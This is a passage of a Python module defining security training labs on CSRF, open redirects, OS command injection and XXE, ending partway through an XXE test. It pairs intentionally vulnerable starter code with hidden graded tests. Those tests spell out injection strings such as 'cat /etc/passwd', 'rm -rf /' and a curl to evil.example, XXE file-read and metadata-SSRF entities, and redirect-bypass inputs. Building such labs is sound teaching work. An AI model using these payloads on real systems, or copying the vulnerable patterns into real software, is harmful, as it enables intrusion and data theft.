"""Security labs 13-19: CSRF, open redirect, OS command injection, XXE, file upload, session fixation / cookie flags, CORS.

Same contract as `secops_labs_code`: vulnerable code the learner fixes, hidden attack cases and hidden legitimate-use cases run in
the coding sandbox. Where a real library or system call is involved (subprocess, an XML parser with entity resolution) a small
stand-in is installed by a PRELUDE that runs before the learner's code and is shown in the read-only public_tests.py."""

from __future__ import annotations

from .secops_code_kit import T, code_lab

# ══ 13. CSRF ═════════════════════════════════════════════════════════════════════════════════════════════════════════════

CSRF_APP = '''\
# app.py - account settings endpoints (framework-free).
# A request is a dict: {"method", "path", "cookies": {"sid": ...}, "headers": {...}, "form": {...}, "query": {...}}
# handle(request) returns (status, body).
import secrets

SESSIONS = {}
USERS = {"alice": {"email": "alice@acme.test", "balance": 500}, "bob": {"email": "bob@acme.test", "balance": 90}}
ORIGIN = "https://bank.acme.test"


def login(user):
    """Create a session for `user` and return the session id."""
    sid = secrets.token_hex(16)
    SESSIONS[sid] = {"user": user}
    return sid


def set_cookie_header(sid):
    """The Set-Cookie header value that carries the session id."""
    return "sid=" + sid + "; Path=/"


def render_form(request):
    """The HTML of the settings form for the logged-in user."""
    return '<form method="post" action="/email"><input name="email"><button>Save</button></form>'


def handle(request):
    sess = SESSIONS.get(request.get("cookies", {}).get("sid"))
    if sess is None:
        return 401, "login required"
    path = request["path"]
    form = {**request.get("query", {}), **request.get("form", {})}
    if path == "/settings":
        return 200, render_form(request)
    if path == "/email":
        USERS[sess["user"]]["email"] = form.get("email", "")
        return 200, "email updated"
    if path == "/transfer":
        amount = int(form.get("amount", 0))
        USERS[sess["user"]]["balance"] -= amount
        USERS[form["to"]]["balance"] += amount
        return 200, "transferred"
    return 404, "not found"
'''

CSRF_HELPERS = '''\
import re

def fresh():
    SESSIONS.clear()
    USERS["alice"] = {"email": "alice@acme.test", "balance": 500}
    USERS["bob"] = {"email": "bob@acme.test", "balance": 90}

def req(method, path, sid, form=None, headers=None, query=None):
    return {"method": method, "path": path, "cookies": ({"sid": sid} if sid else {}), "headers": dict(headers or {}),
            "form": dict(form or {}), "query": dict(query or {})}

def token_of(sid):
    status, body = handle(req("GET", "/settings", sid))
    assert status == 200, "GET /settings must still work (got %s)" % status
    m = re.search(r"name=[\\"']csrf_token[\\"'][^>]*value=[\\"']([^\\"']+)", body) or re.search(r"value=[\\"']([^\\"']+)[\\"'][^>]*name=[\\"']csrf_token[\\"']", body)
    assert m, "the settings form has no hidden csrf_token field"
    return m.group(1)

def attempt(fn, *a, **k):
    try:
        return fn(*a, **k)
    except Exception:
        return None

def email(user="alice"):
    return USERS[user]["email"]
'''

CSRF_TESTS = [
    T("t1", "attack", "POST without a token changes the email", r'''
        fresh(); sid = login("alice")
        r = attempt(handle, req("POST", "/email", sid, {"email": "evil@x.test"}))
        assert email() == "alice@acme.test", "a cross-site form post changed the email with no CSRF token"
    ''', True),
    T("t1", "attack", "empty or garbage token", r'''
        fresh(); sid = login("alice")
        for tok in ("", "x", "0", "null", "csrf_token"):
            attempt(handle, req("POST", "/email", sid, {"email": "evil@x.test", "csrf_token": tok}))
            assert email() == "alice@acme.test", "the token %r was accepted" % tok
    '''),
    T("t1", "attack", "money moves on a forged POST", r'''
        fresh(); sid = login("alice")
        attempt(handle, req("POST", "/transfer", sid, {"to": "bob", "amount": "400"}))
        assert USERS["alice"]["balance"] == 500, "a forged transfer was executed"
    ''', True),
    T("t1", "attack", "state change through GET (an <img> tag is enough)", r'''
        fresh(); sid = login("alice")
        attempt(handle, req("GET", "/email", sid, query={"email": "evil@x.test"}))
        attempt(handle, req("GET", "/transfer", sid, query={"to": "bob", "amount": "400"}))
        assert email() == "alice@acme.test" and USERS["alice"]["balance"] == 500, "GET changed state"
    '''),
    T("t1", "legit", "settings page loads and renders a form", r'''
        fresh(); sid = login("alice")
        status, body = handle(req("GET", "/settings", sid)); assert status == 200 and "<form" in body
        assert handle(req("GET", "/settings", None))[0] == 401, "anonymous users must still be refused"
    ''', True),
    T("t1", "legit", "a request with the page's token succeeds", r'''
        fresh(); sid = login("alice"); tok = token_of(sid)
        status, _ = handle(req("POST", "/email", sid, {"email": "new@acme.test", "csrf_token": tok}))
        assert status == 200 and email() == "new@acme.test", "a legitimate form post was refused (status %s)" % status
    ''', True),
    T("t2", "attack", "another user's token", r'''
        fresh(); a = login("alice"); b = login("bob"); tb = token_of(b)
        attempt(handle, req("POST", "/email", a, {"email": "evil@x.test", "csrf_token": tb}))
        assert email() == "alice@acme.test", "bob's token worked on alice's session: the token must be bound to the session"
    ''', True),
    T("t2", "attack", "predictable tokens", r'''
        fresh(); sids = [login("alice") for _ in range(6)]; toks = [token_of(s) for s in sids]
        assert len(set(toks)) == 6, "two sessions share a token"
        for s, t in zip(sids, toks):
            assert t != s and s not in t and len(t) >= 20, "the token is derived from or equal to the session id / too short"
        import hashlib
        for s, t in zip(sids, toks):
            assert t not in (hashlib.md5(s.encode()).hexdigest(), hashlib.sha256(s.encode()).hexdigest()), "token = hash(session id) is predictable by anyone who can read the cookie"
    '''),
    T("t2", "attack", "a token from a logged-out session", r'''
        fresh(); old = login("alice"); told = token_of(old); new = login("alice")
        attempt(handle, req("POST", "/email", new, {"email": "evil@x.test", "csrf_token": told}))
        assert email() == "alice@acme.test", "a token from another session of the same user was accepted"
    '''),
    T("t2", "legit", "token stays the same for a session and works as a header", r'''
        fresh(); sid = login("alice"); t1 = token_of(sid); t2 = token_of(sid)
        assert t1 == t2, "the token changed between two page loads of one session (breaks two open tabs)"
        status, _ = handle(req("POST", "/email", sid, {"email": "hdr@acme.test"}, headers={"X-CSRF-Token": t1}))
        assert status == 200 and email() == "hdr@acme.test", "the X-CSRF-Token header must be accepted (single-page apps use it)"
    ''', True),
    T("t2", "legit", "transfer with a token", r'''
        fresh(); sid = login("alice"); tok = token_of(sid)
        status, _ = handle(req("POST", "/transfer", sid, {"to": "bob", "amount": "50", "csrf_token": tok}))
        assert status == 200 and USERS["alice"]["balance"] == 450 and USERS["bob"]["balance"] == 140
    '''),
    T("t3", "attack", "valid token but a foreign Origin", r'''
        fresh(); sid = login("alice"); tok = token_of(sid)
        for origin in ("https://evil.example", "https://bank.acme.test.evil.example", "http://bank.acme.test", "null"):
            attempt(handle, req("POST", "/email", sid, {"email": "evil@x.test", "csrf_token": tok}, headers={"Origin": origin}))
            assert email() == "alice@acme.test", "Origin %r was accepted" % origin
    ''', True),
    T("t3", "attack", "valid token but a foreign Referer", r'''
        fresh(); sid = login("alice"); tok = token_of(sid)
        attempt(handle, req("POST", "/email", sid, {"email": "evil@x.test", "csrf_token": tok}, headers={"Referer": "https://evil.example/page"}))
        assert email() == "alice@acme.test", "a cross-site Referer was accepted"
    '''),
    T("t3", "attack", "session cookie flags", r'''
        h = set_cookie_header("abc").lower()
        assert "httponly" in h, "the session cookie is readable by scripts: add HttpOnly"
        assert "secure" in h, "the session cookie is sent over plain HTTP: add Secure"
        assert "samesite=lax" in h or "samesite=strict" in h, "add SameSite=Lax (or Strict) so the browser withholds the cookie on cross-site POSTs"
    ''', True),
    T("t3", "legit", "same-origin requests with the token work", r'''
        fresh(); sid = login("alice"); tok = token_of(sid)
        status, _ = handle(req("POST", "/email", sid, {"email": "a1@acme.test", "csrf_token": tok}, headers={"Origin": ORIGIN}))
        assert status == 200 and email() == "a1@acme.test", "same-origin Origin header was refused"
        status, _ = handle(req("POST", "/email", sid, {"email": "a2@acme.test", "csrf_token": tok}, headers={"Referer": ORIGIN + "/settings"}))
        assert status == 200 and email() == "a2@acme.test", "same-origin Referer was refused"
    ''', True),
    T("t3", "legit", "requests without Origin or Referer but with a token", r'''
        fresh(); sid = login("alice"); tok = token_of(sid)
        status, _ = handle(req("POST", "/email", sid, {"email": "a3@acme.test", "csrf_token": tok}))
        assert status == 200 and email() == "a3@acme.test", "privacy tools strip Origin and Referer: a valid token alone must still work"
        assert "sid=" in set_cookie_header("zz") and "Path=/" in set_cookie_header("zz")
    '''),
]

code_lab(
    "sec-csrf-token-protect", title="Bank settings: stop cross-site request forgery",
    ticket=("A pen-tester made an alice-only page that silently changed her e-mail address and moved money when she visited it. "
            "The settings service trusts any request that carries the session cookie and even changes state on GET. Add a "
            "per-session CSRF token, refuse state changes on GET, check Origin/Referer, and give the session cookie "
            "HttpOnly, Secure and SameSite flags. Legitimate forms, SPA header requests and privacy-stripped clients must keep working."),
    starter={"app.py": CSRF_APP}, order=["app.py"], helpers=CSRF_HELPERS, tests=CSRF_TESTS, open_file="app.py",
    task_defs=[
        ("t1", "State changes need a valid CSRF token and GET never changes state; the settings page still loads and a tokened post works",
         "In handle(): only POST may reach /email and /transfer (return 405 otherwise) and a POST must carry a token that matches the session's."),
        ("t2", "The token is random, bound to one session, embedded in the form as csrf_token and also accepted as the X-CSRF-Token header",
         "Store secrets.token_urlsafe(32) in the session at login, print it as a hidden input in render_form, compare with hmac.compare_digest, and read it from form or header."),
        ("t3", "A foreign Origin or Referer is refused even with a valid token, and the session cookie has HttpOnly, Secure and SameSite",
         "If Origin (or Referer) is present it must start with ORIGIN + '/' or equal it exactly; add '; HttpOnly; Secure; SameSite=Lax' to the cookie."),
    ],
    limits=["Requests are plain dictionaries and the cookie is a header string: no browser enforces SameSite here, so the cookie task is checked on the header text only.",
            "Real frameworks ship CSRF middleware; the point of the lab is to see exactly what that middleware has to check."],
    grading="Hidden cases: forged POST/GET variants (empty, wrong-session and stale tokens, foreign Origin/Referer) and legitimate form, header and token-only requests against your app.py.")

# ══ 14. Open redirect ════════════════════════════════════════════════════════════════════════════════════════════════════

REDIR_APP = '''\
# app.py - redirects after login and the outbound-link interstitial for shop.acme.test
HOST = "shop.acme.test"
PARTNERS = {"partner.example.test", "docs.example.test"}


def safe_next(next_url):
    """The path (or URL) to redirect to after login. Must stay on this site; default "/"."""
    return next_url or "/"


def login_redirect(next_url):
    """Response headers of the 302 sent after a successful login."""
    return {"Status": "302", "Location": safe_next(next_url)}


def outbound_allowed(url):
    """May /out?url=<url> send the visitor to this partner site?"""
    return url.startswith("http") and "example.test" in url
'''

REDIR_HELPERS = '''\
from urllib.parse import urlsplit

def loc(next_url):
    return str(login_redirect(next_url)["Location"])

def stays_on_site(location):
    """True when a browser following this Location would stay on shop.acme.test."""
    v = "".join(ch for ch in location if ord(ch) > 32)       # browsers drop tabs, newlines and spaces in URLs
    v = v.replace("\\\\", "/")                                   # ...and treat backslash like a slash
    if v.startswith("//"):
        return False
    p = urlsplit(v)
    if p.scheme:
        return p.scheme in ("http", "https") and p.hostname == HOST
    return v.startswith("/")
'''

REDIR_TESTS = [
    T("t1", "attack", "absolute external URL", r'''
        for u in ("https://evil.example/phish", "http://evil.example", "HTTPS://EVIL.EXAMPLE/", "ftp://evil.example/x"):
            assert stays_on_site(loc(u)), "redirected to %r" % loc(u)
    ''', True),
    T("t1", "attack", "protocol-relative and backslash tricks", r'''
        for u in ("//evil.example", "///evil.example", "/\\evil.example", "\\\\evil.example", "/\\/evil.example", "////evil.example/%2e%2e"):
            assert stays_on_site(loc(u)), "redirected to %r" % loc(u)
    ''', True),
    T("t1", "attack", "scheme tricks and whitespace", r'''
        for u in ("javascript:alert(1)", "data:text/html,<script>1</script>", " //evil.example", "\t//evil.example", "/\t/evil.example", "java\nscript:alert(1)", "https:evil.example", "https:/evil.example"):
            assert stays_on_site(loc(u)), "redirected to %r" % loc(u)
    '''),
    T("t1", "attack", "userinfo and lookalike hosts", r'''
        for u in ("https://shop.acme.test@evil.example/", "https://shop.acme.test.evil.example/", "https://evil.example/?shop.acme.test", "https://shop.acme.test:pw@evil.example"):
            assert stays_on_site(loc(u)), "redirected to %r" % loc(u)
    '''),
    T("t1", "legit", "ordinary local paths", r'''
        for u in ("/orders", "/orders?id=5&tab=items#top", "/account/settings", "/a/b/c.html", "/search?q=a%20b"):
            assert loc(u) == u, "a normal local path %r was changed to %r" % (u, loc(u))
    ''', True),
    T("t1", "legit", "missing or empty next", r'''
        for u in (None, "", "/"):
            assert loc(u) == "/", "next=%r should land on /" % (u,)
    ''', True),
    T("t2", "legit", "an absolute URL of our own site is accepted", r'''
        out = loc("https://shop.acme.test/orders?id=1")
        assert out in ("/orders?id=1", "https://shop.acme.test/orders?id=1"), "same-site absolute URL became %r" % out
    '''),
    T("t2", "attack", "header injection through next", r'''
        h = login_redirect("/ok\r\nSet-Cookie: sid=attacker")
        assert all("\r" not in str(v) and "\n" not in str(v) for v in h.values()), "CR/LF in next reached a response header"
        assert "Set-Cookie" not in h, "a header was injected"
    ''', True),
    T("t2", "attack", "encoded line breaks", r'''
        h = login_redirect("/ok%0d%0aSet-Cookie:%20sid=attacker")
        assert all("\r" not in str(v) and "\n" not in str(v) for v in h.values())
        assert "Set-Cookie" not in h
    '''),
    T("t2", "legit", "status stays 302", r'''
        assert login_redirect("/orders")["Status"] == "302" and login_redirect("/orders")["Location"] == "/orders"
    '''),
    T("t3", "attack", "outbound link to a lookalike partner domain", r'''
        for u in ("https://partner.example.test.evil.example/", "https://evilpartner.example.test/", "https://evil.example/?u=partner.example.test",
                  "https://partner.example.test@evil.example/", "javascript://partner.example.test/%0aalert(1)", "//evil.example", "https://docs.example.test.evil.example"):
            assert not outbound_allowed(u), "outbound_allowed accepted %r" % u
    ''', True),
    T("t3", "attack", "plain http and odd ports", r'''
        assert not outbound_allowed("http://partner.example.test/"), "plain http partner links must be refused"
        assert not outbound_allowed("https://partner.example.test:8443@evil.example/")
        assert not outbound_allowed("")
    '''),
    T("t3", "legit", "listed partners", r'''
        assert outbound_allowed("https://partner.example.test/docs?id=1")
        assert outbound_allowed("https://docs.example.test/")
        assert outbound_allowed("https://PARTNER.example.test/")
    ''', True),
]

code_lab(
    "sec-open-redirect-next", title="Login redirects: close the open redirect without breaking deep links",
    ticket=("Phishing mails use https://shop.acme.test/login?next=https://evil.example to land customers on a lookalike page after a real login. "
            "Make safe_next keep the visitor on this site (browsers forgive backslashes, tabs and protocol-relative URLs, so a naive "
            "startswith check fails), keep response headers free of CR/LF, and make the partner allow-list match the real hostname, not a substring."),
    starter={"app.py": REDIR_APP}, order=["app.py"], helpers=REDIR_HELPERS, tests=REDIR_TESTS, open_file="app.py",
    task_defs=[
        ("t1", "safe_next never returns an off-site location (absolute, protocol-relative, backslash, scheme and userinfo tricks) and keeps local deep links intact",
         "Normalise first (drop control characters, turn backslashes into slashes), parse with urlsplit, accept only a path that starts with a single / or an http(s) URL whose hostname equals HOST."),
        ("t2", "The 302 Location is built safely: CR/LF cannot inject headers and same-site absolute URLs still work",
         "After validation, refuse (return '/') any value that still contains \\r, \\n or a percent-encoded %0d/%0a."),
        ("t3", "outbound_allowed matches the exact partner hostname over https, not a substring or lookalike",
         "urlsplit(url): require scheme https and hostname.lower() in PARTNERS."),
    ],
    limits=["The browser behaviour the checks assume (dropping tabs/newlines, backslash as slash, protocol-relative URLs) follows the WHATWG URL parsing rules for the common cases only."],
    grading="Hidden cases: over a dozen redirect-bypass spellings per task plus legitimate deep links, run against your app.py.")

# ══ 15. OS command injection ═════════════════════════════════════════════════════════════════════════════════════════════

CMD_PRELUDE = '''\
# Stand-ins installed before your code: nothing is executed; every attempt to run a program is recorded.
import os as _os
import subprocess as _subprocess

SPAWNED = []

class _Done:
    returncode = 0
    stdout = b"ok"
    stderr = b""
    def check_returncode(self):
        return None

def _record(kind):
    def fake(args, *a, **k):
        SPAWNED.append({"kind": kind, "args": args, "shell": bool(k.get("shell")), "kw": k})
        return _Done() if kind in ("run",) else (b"ok" if kind == "check_output" else 0)
    return fake

_subprocess.run = _record("run")
_subprocess.call = _record("call")
_subprocess.check_call = _record("check_call")
_subprocess.check_output = _record("check_output")
class _Popen:
    def __init__(self, args, *a, **k):
        SPAWNED.append({"kind": "Popen", "args": args, "shell": bool(k.get("shell")), "kw": k})
        self.returncode = 0
    def communicate(self, *a, **k):
        return (b"ok", b"")
    def wait(self, *a, **k):
        return 0
_subprocess.Popen = _Popen
_os.system = lambda cmd: (SPAWNED.append({"kind": "system", "args": cmd, "shell": True, "kw": {}}), 0)[1]
_os.popen = lambda cmd, *a, **k: (SPAWNED.append({"kind": "popen", "args": cmd, "shell": True, "kw": {}}), __import__("io").StringIO("ok"))[1]
'''

CMD_APP = '''\
# app.py - helpers an ops dashboard uses to run diagnostics. The values come from an HTTP form.
import os
import subprocess


def ping_host(host):
    """Run `ping -c 3 <host>` and return its output text."""
    return subprocess.run("ping -c 3 " + host, shell=True, capture_output=True, text=True).stdout


def convert_image(filename, fmt):
    """Convert uploads/<filename> to <fmt> with ImageMagick: `convert uploads/<filename> out/<name>.<fmt>`."""
    os.system("convert uploads/" + filename + " out/" + filename.rsplit(".", 1)[0] + "." + fmt)
    return "out/" + filename.rsplit(".", 1)[0] + "." + fmt


def archive_logs(name):
    """Pack /var/log/app/<name>*.log into /backup/<name>.tgz with tar."""
    os.system("tar czf /backup/" + name + ".tgz /var/log/app/" + name + "*.log")
    return "/backup/" + name + ".tgz"
'''

CMD_HELPERS = '''\
import re

def clear():
    del SPAWNED[:]

def attempt(fn, *a):
    try:
        return fn(*a)
    except Exception:
        return None

def check_spawns(untrusted):
    """No shell, no string command, and the untrusted text is never an option the program would interpret."""
    for c in SPAWNED:
        assert not c["shell"], "a shell was used (%s) with: %r" % (c["kind"], c["args"])
        assert isinstance(c["args"], (list, tuple)), "the command was passed as one string: %r" % (c["args"],)
        args = [str(x) for x in c["args"]]
        for i, a in enumerate(args):
            if untrusted and untrusted in a and a.startswith("-"):
                assert "--" in args[:i], "the value %r reaches the program as an option (put -- before user data or reject it)" % a
    return True
'''

CMD_TESTS = [
    T("t1", "attack", "shell metacharacters in the host", r'''
        for host in ("8.8.8.8; cat /etc/passwd", "x && id", "$(id)", "`id`", "a | b", "a\nid", "x > /tmp/pwn"):
            clear(); attempt(ping_host, host)
            check_spawns(None)
            assert not any(host in " ".join(map(str, c["args"])) and len(c["args"]) == 1 for c in SPAWNED if isinstance(c["args"], (list, tuple))), "the injected text became a command"
    ''', True),
    T("t1", "attack", "argument injection", r'''
        for host in ("-f", "--help", "-c1000000", "-I eth0", "-w -1"):
            clear(); attempt(ping_host, host)
            check_spawns(host.split()[0])
    '''),
    T("t1", "attack", "an injected host is not simply passed along", r'''
        clear(); attempt(ping_host, "8.8.8.8; id")
        joined = " ".join(" ".join(map(str, c["args"])) if isinstance(c["args"], (list, tuple)) else str(c["args"]) for c in SPAWNED)
        assert "; id" not in joined or all(not c["shell"] and isinstance(c["args"], (list, tuple)) for c in SPAWNED), "unsafe spawn"
    '''),
    T("t1", "legit", "ordinary hosts are pinged with a real argv", r'''
        for host in ("example.com", "10.0.0.5", "db-1.internal.acme.test", "2001:db8::1"):
            clear(); ping_host(host)
            assert SPAWNED, "ping_host(%r) ran nothing" % host
            c = SPAWNED[-1]
            assert isinstance(c["args"], (list, tuple)) and c["args"][0] == "ping" and host in c["args"] and "-c" in c["args"], "unexpected command %r" % (c["args"],)
    ''', True),
    T("t2", "attack", "shell metacharacters in the filename", r'''
        for name in ("a.png; rm -rf /", "$(id).png", "`id`.png", "a.png && curl evil.example", "a b.png | sh", "x\n.png"):
            clear(); attempt(convert_image, name, "jpg")
            check_spawns(None)
    ''', True),
    T("t2", "attack", "format injection", r'''
        for fmt in ("jpg; id", "png --delete", "../../etc/cron.d/x", "jpg && id", "$(id)", ""):
            clear(); attempt(convert_image, "a.png", fmt)
            check_spawns(None)
            assert not SPAWNED or all(str(a) != fmt or fmt in ("jpg",) for c in SPAWNED for a in c["args"]), "the unchecked format %r reached the program" % fmt
    '''),
    T("t2", "attack", "a filename that looks like an option", r'''
        for name in ("-delete.png", "--version", "-write.png"):
            clear(); attempt(convert_image, name, "jpg")
            check_spawns(name)
    '''),
    T("t2", "legit", "normal conversions", r'''
        for name, fmt in (("photo.png", "jpg"), ("my holiday photo.PNG", "webp"), ("scan-001.tiff", "png"), ("naïve.jpg", "png")):
            clear(); out = convert_image(name, fmt)
            assert SPAWNED and isinstance(SPAWNED[-1]["args"], (list, tuple)) and SPAWNED[-1]["args"][0] == "convert", "convert was not run as an argv list for %r" % name
            assert any(name in str(a) for a in SPAWNED[-1]["args"]), "the real filename %r must reach convert unchanged" % name
            assert out.endswith("." + fmt), "return value %r" % out
    ''', True),
    T("t3", "attack", "archive name tricks", r'''
        for name in ("app; id", "../../etc/passwd", "x$(id)", "-I/bin/sh", "a b", "x*", "../x", "/abs"):
            clear(); attempt(archive_logs, name)
            check_spawns(None)
            for c in SPAWNED:
                for a in c["args"]:
                    assert ".." not in str(a) and not str(name).startswith("/") or str(a) != str(name), "path traversal reached tar: %r" % (c["args"],)
    ''', True),
    T("t3", "attack", "option-like archive names", r'''
        for name in ("--to-command=id", "-T/etc/passwd", "--checkpoint-action=exec=id"):
            clear(); attempt(archive_logs, name)
            check_spawns(name)
            assert not SPAWNED or not any(name in " ".join(map(str, c["args"])) for c in SPAWNED), "an option-like name reached tar"
    '''),
    T("t3", "legit", "a normal archive", r'''
        for name in ("app", "app-2026.10", "worker_1"):
            clear(); out = archive_logs(name)
            assert out == "/backup/%s.tgz" % name, "return %r" % out
            c = SPAWNED[-1]
            assert isinstance(c["args"], (list, tuple)) and c["args"][0] == "tar" and not c["shell"]
            assert any(name in str(a) for a in c["args"][1:])
    ''', True),
]

code_lab(
    "sec-command-injection-subprocess", title="Ops dashboard: remove the OS command injection",
    ticket=("The diagnostics page builds shell command lines from form fields (host to ping, image to convert, log set to archive). "
            "`8.8.8.8; cat /etc/passwd` already works. Run each program with an argument list and no shell, refuse values that "
            "would be read as options, and validate what can be validated (host names, image formats, archive names) without "
            "breaking names with spaces or accents."),
    starter={"app.py": CMD_APP}, order=["app.py"], helpers=CMD_HELPERS, tests=CMD_TESTS, open_file="app.py", prelude=CMD_PRELUDE,
    task_defs=[
        ("t1", "ping_host never uses a shell, rejects option-like and metacharacter hosts, and still pings real hosts as an argv list",
         "subprocess.run(['ping', '-c', '3', host]) after validating host with a hostname/IP check (ipaddress or a strict regex); a host starting with '-' is rejected."),
        ("t2", "convert_image runs convert without a shell, only for allow-listed formats, with user data after '--' or rejected when it starts with '-'",
         "fmt in {'png','jpg','webp','tiff'}; subprocess.run(['convert', '--', src, dst]) where src/dst are built with os.path and a leading '-' is refused."),
        ("t3", "archive_logs validates the name (letters, digits, dot, dash, underscore; no leading dash, no path) and runs tar as an argv list",
         "re.fullmatch(r'[A-Za-z0-9][A-Za-z0-9._-]*', name) else ValueError; glob in Python (or pass the files) instead of a shell wildcard."),
    ],
    limits=["Nothing is executed: subprocess and os.system are replaced by recorders (the prelude is shown in public_tests.py), so the checks look at HOW a command would be started, not at its effects.",
            "Only the spawn functions of subprocess and os are intercepted; code that reaches other primitives (ctypes, os.exec*, pty) is outside this model."],
    grading="Hidden cases: a dozen injection and option-injection payloads per function plus legitimate names (spaces, accents, IPv6) against your app.py.")

# ══ 16. XXE ══════════════════════════════════════════════════════════════════════════════════════════════════════════════

XXE_PRELUDE = '''\
# `xmlkit` is a model of a libxml-style parser (the real hazards: entity resolution, external DTDs, network fetches, entity
# expansion). Nothing touches the real disk or network: the "disk" below is a dict and every network fetch is recorded.
import re as _re
import sys as _sys
import types as _types
import xml.etree.ElementTree as _ET

FAKE_DISK = {"/etc/passwd": "root:x:0:0:root:/root:/bin/bash\\nsvc-billing:x:998:998::/srv/billing:/usr/sbin/nologin",
             "/app/secrets.env": "DB_PASSWORD=Winter2026-prod"}
FAKE_NET = []
BOMB_FLAG = {"hit": False}


class XMLSecurityError(Exception):
    pass


def _parse(text, resolve_entities=True, load_external_dtd=True, allow_network=True, forbid_dtd=False, max_entity_expansion=None):
    if isinstance(text, bytes):
        text = text.decode("utf-8")
    m = _re.search(r"<!DOCTYPE[^\\[>]*(\\[(.*?)\\])?\\s*>", text, _re.S)
    ents = {}
    if m:
        if forbid_dtd:
            raise XMLSecurityError("DTD is forbidden")
        text = text[:m.start()] + text[m.end():]
        ext = _re.search(r"<!DOCTYPE[^\\[>]*SYSTEM\\s+[\\"']([^\\"']+)[\\"']", m.group(0))
        if ext and load_external_dtd:
            uri = ext.group(1)
            if uri.startswith("http"):
                if not allow_network:
                    raise XMLSecurityError("network access denied: " + uri)
                FAKE_NET.append(uri)
        for em in _re.finditer(r"<!ENTITY\\s+(%\\s+)?(\\w+)\\s+(SYSTEM\\s+)?[\\"']([^\\"']*)[\\"']\\s*>", m.group(2) or ""):
            ents[em.group(2)] = (bool(em.group(3)), em.group(4))
    budget = {"n": 0}

    def expand(value, depth=0):
        def sub(mm):
            name = mm.group(1)
            if name in ("amp", "lt", "gt", "quot", "apos") or name not in ents:
                return mm.group(0)
            if not resolve_entities:
                return mm.group(0)
            is_sys, val = ents[name]
            if is_sys:
                if val.startswith("file://"):
                    if not load_external_dtd and False:
                        return ""
                    return FAKE_DISK.get(val[7:], "")
                if val.startswith("http"):
                    if not allow_network:
                        raise XMLSecurityError("network access denied: " + val)
                    FAKE_NET.append(val)
                    return "[remote content]"
                return ""
            budget["n"] += len(val)
            if max_entity_expansion is not None and budget["n"] > max_entity_expansion:
                raise XMLSecurityError("entity expansion limit exceeded")
            if budget["n"] > 20000:
                BOMB_FLAG["hit"] = True
                raise MemoryError("entity expansion exhausted memory")
            return expand(val, depth + 1) if depth < 12 else val
        return _re.sub(r"&(\\w+);", sub, value)

    body = expand(text) if ents and resolve_entities else text
    try:
        return _ET.fromstring(body)
    except _ET.ParseError as exc:
        raise XMLSecurityError("not well-formed: %s" % exc)


_mod = _types.ModuleType("xmlkit")
_mod.parse = _parse
_mod.XMLSecurityError = XMLSecurityError
_sys.modules["xmlkit"] = _mod
'''

XXE_APP = '''\
# app.py - XML importers of the finance portal. `xmlkit.parse(text, **options)` returns an ElementTree element.
# Options (see xmlkit_notes.txt): resolve_entities, load_external_dtd, allow_network, forbid_dtd, max_entity_expansion
import xmlkit


def parse_invoice(xml_text):
    """-> {"id": str, "customer": str, "lines": [(sku, qty)], "total": str}"""
    root = xmlkit.parse(xml_text)
    return {"id": root.get("id"), "customer": (root.findtext("customer") or ""),
            "lines": [(l.get("sku"), int(l.get("qty", "1"))) for l in root.iter("line")], "total": (root.findtext("total") or "")}


def parse_settings(xml_text):
    """-> {name: value} from <settings><s name="x">v</s>...</settings>"""
    root = xmlkit.parse(xml_text)
    return {s.get("name"): (s.text or "") for s in root.iter("s")}


def parse_feed(xml_text):
    """-> [titles] of an RSS-like feed supplied by a partner"""
    root = xmlkit.parse(xml_text)
    return [(i.findtext("title") or "") for i in root.iter("item")]
'''

XXE_NOTES = '''\
xmlkit.parse(text, resolve_entities=True, load_external_dtd=True, allow_network=True, forbid_dtd=False, max_entity_expansion=None)

  resolve_entities       False: &name; references to entities declared in a DOCTYPE are left alone (not expanded)
  load_external_dtd      False: <!DOCTYPE x SYSTEM "http://..."> is not fetched
  allow_network          False: a fetch that would go to http(s) raises xmlkit.XMLSecurityError instead of connecting
  forbid_dtd             True: any DOCTYPE raises xmlkit.XMLSecurityError (what defusedxml does)
  max_entity_expansion   an int: more expanded characters than this raise xmlkit.XMLSecurityError

Any of these can be combined; rejecting the input before calling parse() (for example when it contains <!DOCTYPE) is also a valid design.
'''

XXE_HELPERS = '''\
def attempt(fn, *a):
    try:
        return fn(*a)
    except Exception:
        return None

def reset():
    del xmlkit_net()[:]
    xmlkit_bomb()["hit"] = False

def xmlkit_net():
    return FAKE_NET

def xmlkit_bomb():
    return BOMB_FLAG

def leaked(obj):
    s = repr(obj)
    return "root:x:0:0" in s or "svc-billing" in s or "Winter2026" in s

FILE_XXE = '<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]><%s>%s</%s>'
'''

XXE_TESTS = [
    T("t1", "attack", "invoice with a file entity", r'''
        reset()
        xml = '<?xml version="1.0"?><!DOCTYPE i [<!ENTITY x SYSTEM "file:///etc/passwd">]><invoice id="1"><customer>&x;</customer><total>1</total></invoice>'
        r = attempt(parse_invoice, xml)
        assert not leaked(r), "the contents of /etc/passwd ended up in the parsed invoice"
    ''', True),
    T("t1", "attack", "secrets file through the settings importer", r'''
        reset()
        xml = '<!DOCTYPE s [<!ENTITY k SYSTEM "file:///app/secrets.env">]><settings><s name="theme">&k;</s></settings>'
        r = attempt(parse_settings, xml)
        assert not leaked(r), "secrets.env was read through an external entity"
    ''', True),
    T("t1", "attack", "partner feed with a file entity", r'''
        reset()
        xml = '<!DOCTYPE f [<!ENTITY p SYSTEM "file:///etc/passwd">]><feed><item><title>&p;</title></item></feed>'
        r = attempt(parse_feed, xml)
        assert not leaked(r), "the feed importer disclosed a local file"
    '''),
    T("t1", "legit", "an ordinary invoice", r'''
        xml = '<?xml version="1.0" encoding="UTF-8"?><invoice id="INV-7"><customer>Zoë &amp; Sons</customer><line sku="A1" qty="2"/><line sku="B2"/><total>41.50</total></invoice>'
        assert parse_invoice(xml) == {"id": "INV-7", "customer": "Zoë & Sons", "lines": [("A1", 2), ("B2", 1)], "total": "41.50"}, parse_invoice(xml)
    ''', True),
    T("t2", "attack", "server-side request forgery through an entity", r'''
        reset()
        xml = '<!DOCTYPE i [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">]><invoice id="1"><customer>&x;</customer></invoice>'
        attempt(parse_invoice, xml)
        assert not xmlkit_net(), "the parser connected to %s" % xmlkit_net()
    ''', True),
    T("t2", "attack", "external DTD fetch", r'''
        reset()
        xml = '<!DOCTYPE s SYSTEM "http://attacker.example/evil.dtd"><settings><s name="a">1</s></settings>'
        attempt(parse_settings, xml)
        assert not xmlkit_net(), "the parser fetched an external DTD: %s" % xmlkit_net()
    ''', True),
    T("t2", "attack", "network entity in the feed", r'''
        reset()
